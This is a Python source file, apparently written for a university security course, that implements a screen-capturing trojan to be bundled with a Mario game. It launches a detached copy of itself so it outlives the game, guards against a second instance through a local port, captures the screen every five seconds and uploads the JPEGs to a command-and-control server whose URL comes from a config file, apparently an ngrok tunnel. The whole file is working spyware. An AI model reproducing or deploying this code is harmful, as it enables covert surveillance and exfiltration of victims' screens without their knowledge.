# trojan.py  --  COSC 3796 Assignment 2 payload
# Grabs the screen every few seconds and POSTs it to the C2 server.
# Runs as its own detached process so it outlives the game.

import io
import os
import socket
import ssl
import subprocess
import sys
import time
import traceback
import urllib.error
import urllib.request

INTERVAL = 5                              # seconds between captures
CONFIG_NAME = "server_url.txt"
DEFAULT_URL = ""                          # optional hard-coded C2 URL
LOCAL_URL = "http://127.0.0.1:5000"       # last-resort fallback, keeps URLs absolute
MUTEX_PORT = 50999                        # single-instance guard
MAX_WIDTH = 1280
JPEG_QUALITY = 60
TIMEOUT = 20
LOG_DIR_NAME = "MarioTrojan"

_SOCK = None


def _base_dir():
    """Directory of the exe when frozen, else of this file."""
    if getattr(sys, "frozen", False):
        return os.path.dirname(sys.executable)
    return os.path.dirname(os.path.abspath(__file__))


def _log_dir():
    """Always-writable location. The exe dir may be read-only (Program Files)."""
    root = os.environ.get("LOCALAPPDATA") or os.path.expanduser("~")
    path = os.path.join(root, LOG_DIR_NAME)
    os.makedirs(path, exist_ok=True)
    return path


LOG_FILE = os.path.join(_log_dir(), "trojan_debug.log")


def _log(msg):
    try:
        with open(LOG_FILE, "a", encoding="utf-8") as f:
            f.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} {msg}\n")
    except OSError:
        pass


def _log_exc(prefix):
    _log(prefix + "\n" + traceback.format_exc())


def _config_paths():
    """Every place server_url.txt might legitimately live, exe dir first."""
    here = _base_dir()
    candidates = [
        os.path.join(here, CONFIG_NAME),
        os.path.join(os.getcwd(), CONFIG_NAME),
    ]
    mei = getattr(sys, "_MEIPASS", None)
    if mei:
        candidates.append(os.path.join(mei, CONFIG_NAME))
    candidates.append(os.path.join(os.path.dirname(here), CONFIG_NAME))

    ordered = []
    for path in candidates:
        if path not in ordered:
            ordered.append(path)
    return ordered


def _read_config_raw():
    """Return (raw_bytes, decoded_text) for server_url.txt, or (b'', '')."""
    raw = b""
    found = None
    for path in _config_paths():
        try:
            with open(path, "rb") as f:
                raw = f.read()
            found = path
            break
        except OSError:
            continue

    if found is None:
        _log(f"config NOT found, tried: {_config_paths()}")
        return b"", ""

    _log(f"config found: {found}")

    text = ""
    for enc in ("utf-8-sig", "utf-16", "latin-1"):
        try:
            text = raw.decode(enc)
            break
        except UnicodeDecodeError:
            continue
    # PowerShell's ">" writes UTF-16LE: strip NULs, BOM residue, quotes.
    return raw, text.replace("\x00", "").strip().strip('"').strip("'")


def _server_url():
    """Read the C2 URL from server_url.txt so ngrok URL changes need no rebuild.

    Never returns an empty string: urllib cannot open a relative URL, so an
    unreadable config must degrade to an absolute one instead of to nothing.
    """
    _, value = _read_config_raw()
    if value.startswith(("http://", "https://")):
        return value.rstrip("/")

    if value:
        _log(f"server_url.txt unusable, ignoring: {value!r}")

    url = (DEFAULT_URL or LOCAL_URL).rstrip("/")
    _log(f"no usable config, falling back to {url}")
    return url


def _ssl_context():
    """Prefer certifi (bundled CA store); fall back to the OS store."""
    try:
        import certifi
        return ssl.create_default_context(cafile=certifi.where())
    except Exception:
        return ssl.create_default_context()


def _alive():
    s = socket.socket()
    s.settimeout(0.25)
    try:
        return s.connect_ex(("127.0.0.1", MUTEX_PORT)) == 0
    finally:
        s.close()


def _spawn(cmd, flags):
    return subprocess.Popen(
        cmd,
        cwd=_base_dir(),
        creationflags=flags,
        close_fds=True,
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )


def ensure_persistent():
    """Called once by the game. Spawns a detached copy of the exe in payload mode."""
    if "--trojan" in sys.argv:
        return
    if _alive():
        _log("payload already listening on guard port, not spawning")
        return

    if getattr(sys, "frozen", False):
        cmd = [sys.executable, "--trojan"]
    else:
        cmd = [sys.executable, os.path.join(_base_dir(), "main.py"), "--trojan"]

    flags = 0
    if os.name == "nt":
        # DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
        flags = 0x00000008 | 0x00000200

    proc = None
    try:
        proc = _spawn(cmd, flags | 0x01000000)     # + CREATE_BREAKAWAY_FROM_JOB
    except OSError as exc:
        _log(f"breakaway spawn denied ({exc}); retrying without it")
        try:
            proc = _spawn(cmd, flags)
        except Exception:
            _log_exc("spawn failed:")
            return
    except Exception:
        _log_exc("spawn failed:")
        return

    _log(f"spawned payload pid={proc.pid}")

    # A PyInstaller onefile bootloader parent exits early on purpose, so trust
    # the guard port rather than proc.poll().
    for _ in range(8):
        time.sleep(0.5)
        if _alive():
            _log("payload bound the guard port")
            return

    _log(f"HARD FAILURE: payload not listening after 4s (poll={proc.poll()})")


def _capture():
    from PIL import ImageGrab
    img = ImageGrab.grab()
    if img.width > MAX_WIDTH:
        img = img.resize((MAX_WIDTH, int(img.height * MAX_WIDTH / img.width)))
    buf = io.BytesIO()
    img.convert("RGB").save(buf, "JPEG", quality=JPEG_QUALITY)
    return buf.getvalue()


def _probe(url):
    """GET a URL and log the status. Returns True on 2xx."""
    try:
        req = urllib.request.Request(
            url,
            headers={
                "ngrok-skip-browser-warning": "1",
                "User-Agent": "MarioTrojan/1.0",
            },
        )
        with urllib.request.urlopen(req, timeout=TIMEOUT, context=_ssl_context()) as r:
            _log(f"probe {url} -> {r.status} {r.read(120)!r}")
            return 200 <= r.status < 300
    except urllib.error.HTTPError as exc:
        _log(f"probe {url} -> HTTP {exc.code} {exc.read()[:120]!r}")
    except Exception as exc:
        _log(f"probe {url} -> {type(exc).__name__}: {exc}")
    return False


def _preflight():
    """One-time reachability probe. Non-fatal; logged either way."""
    return _probe(_server_url() + "/health")


def _send(blob):
    url = _server_url() + "/upload"
    req = urllib.request.Request(
        url,
        data=blob,
        headers={
            "Content-Type": "application/octet-stream",
            "ngrok-skip-browser-warning": "1",
            "User-Agent": "MarioTrojan/1.0",
        },
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=TIMEOUT, context=_ssl_context()) as r:
        body = r.read(120)
        _log(f"POST {url} -> {r.status} {body!r}")


def run_trojan():
    """Payload main loop. Binds the guard port; exits if one is already running."""
    global _SOCK
    _SOCK = socket.socket()
    _SOCK.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        _SOCK.bind(("127.0.0.1", MUTEX_PORT))
        _SOCK.listen(4)
    except OSError as exc:
        _log(f"mutex bind failed, another instance is running: {exc}")
        _SOCK.close()
        return

    _log(f"BOOT pid={os.getpid()} frozen={getattr(sys, 'frozen', False)} argv={sys.argv}")
    target = _server_url()
    _log(f"target={target}/upload")
    _preflight()

    while True:
        started = time.time()
        try:
            blob = _capture()
            _log(f"captured {len(blob)} bytes")
            _send(blob)
        except urllib.error.HTTPError as exc:
            _log(f"upload rejected: HTTP {exc.code} {exc.read()[:200]!r}")
        except Exception:
            _log_exc("loop error:")
        elapsed = time.time() - started
        time.sleep(max(0.0, INTERVAL - elapsed))


def run_once():
    """Foreground single shot for testing: py main.py --trojan-once"""
    _log(f"ONE-SHOT pid={os.getpid()} target={_server_url()}/upload")
    _preflight()
    try:
        blob = _capture()
        print(f"captured {len(blob)} bytes")
        _send(blob)
        print("upload ok")
    except Exception:
        _log_exc("one-shot failed:")
        traceback.print_exc()
        return 1
    return 0


def run_diag():
    """Environment and reachability checks. Prints PASS/FAIL per item."""
    fails = 0

    def report(name, ok, detail=""):
        nonlocal fails
        print(f"[{'PASS' if ok else 'FAIL'}] {name}{(': ' + detail) if detail else ''}")
        if not ok:
            fails += 1

    print(f"interpreter : {sys.executable}")
    print(f"frozen      : {getattr(sys, 'frozen', False)}")
    print(f"base dir    : {_base_dir()}")
    print(f"log file    : {LOG_FILE}")
    report("log dir writable", os.access(_log_dir(), os.W_OK))

    print("config paths:")
    for path in _config_paths():
        print(f"  {'HIT ' if os.path.exists(path) else 'miss'} {path}")
    raw, value = _read_config_raw()
    print(f"config bytes: {raw[:80]!r}")
    report("server_url.txt found", bool(raw))
    report("config decodes to a URL", value.startswith(("http://", "https://")), repr(value[:60]))
    print(f"resolved URL: {_server_url()}/upload")

    report("guard port free (no other payload)", not _alive(), str(MUTEX_PORT))

    try:
        from PIL import ImageGrab
        report("PIL import", True)
    except Exception as exc:
        report("PIL import", False, f"{type(exc).__name__}: {exc}")
        ImageGrab = None

    if ImageGrab is not None:
        try:
            img = ImageGrab.grab()
            out = os.path.join(_log_dir(), "diag_capture.jpg")
            img.convert("RGB").save(out, "JPEG", quality=70)
            report("screen capture", True, f"{img.width}x{img.height} -> {out}")
        except Exception as exc:
            report("screen capture", False, f"{type(exc).__name__}: {exc}")

    report("local server /health", _probe(LOCAL_URL + "/health"), LOCAL_URL)
    report("configured /health", _preflight(), _server_url())

    print(f"\n{'ALL PASS' if not fails else str(fails) + ' CHECK(S) FAILED'}")
    return 0 if not fails else 1